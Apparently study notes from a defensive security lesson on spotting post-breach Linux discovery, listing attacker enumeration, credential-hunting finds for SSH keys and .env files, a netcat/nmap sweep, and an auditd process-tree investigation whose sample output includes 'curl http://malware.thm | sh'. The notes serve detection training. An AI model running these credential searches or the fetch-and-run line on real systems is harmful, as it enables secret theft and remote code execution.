# Discovery - Post-Breach Enumeration

## Initial Discovery Commands

After breaching a system, attackers run basic discovery:

```bash
# OS and Filesystem Discovery
pwd
ls /
env
uname -a
lsb_release -a
hostname

# User and Groups Discovery
id
whoami
w
last
cat /etc/sudoers
cat /etc/passwd

# Process and Network Discovery
ps aux
top
ip a
ip r
arp -a
ss -tnlp
netstat -tnlp

# Cloud or Sandbox Discovery
systemd-detect-virt
lsmod
uptime
pgrep "<edr-or-sandbox>"
```

### Key Indicator: whoami

**HIGH CONFIDENCE ATTACK INDICATOR**
- Legitimate applications rarely need whoami
- Adversaries almost always run it after breach
- Can create detection rule: ANY whoami execution

## Specialized Discovery

### For Data Stealing
```bash
history | grep pass
find / -name .env
find /home -name id_rsa
find / -name "*.key"
find / -name "config.php"
```

### For Crypto Mining
```bash
cat /proc/cpuinfo
lscpu | grep Model
free -m
top
htop
```

### For Network Scanning
```bash
ping <ip>
for ip in 192.168.1.{1..254}; do nc -w 1 $ip 22 done
nmap -sP 192.168.1.0/24
```

## Detection Method: Process Tree

```bash
# Alert: whoami execution detected
ausearch -i -x whoami
# Result: ppid=3898 (parent process ID)

# Check parent process
ausearch -i --pid 3898
# Result: /usr/bin/bash /tmp/lp.sh
# = Shell script running discovery

# Check script's parent
ausearch -i --pid 3840
# Result: ppid=1 (system process)
# But script contains multiple discovery commands

# List all child processes of lp.sh
ausearch -i --ppid 3898 | grep proctitle
# Results:
# /bin/sh -c whoami
# /bin/sh -c ls -la
# /bin/sh -c curl http://malware.thm | sh
# = CONFIRMED MALICIOUS SCRIPT
```

## Red Flags

✅ Multiple discovery commands in quick succession  
✅ Commands run by service account (not admin)  
✅ Commands from web service parent process  
✅ whoami execution from unusual parent  
✅ Discovery followed by credential hunting  
✅ Discovery followed by network scanning  

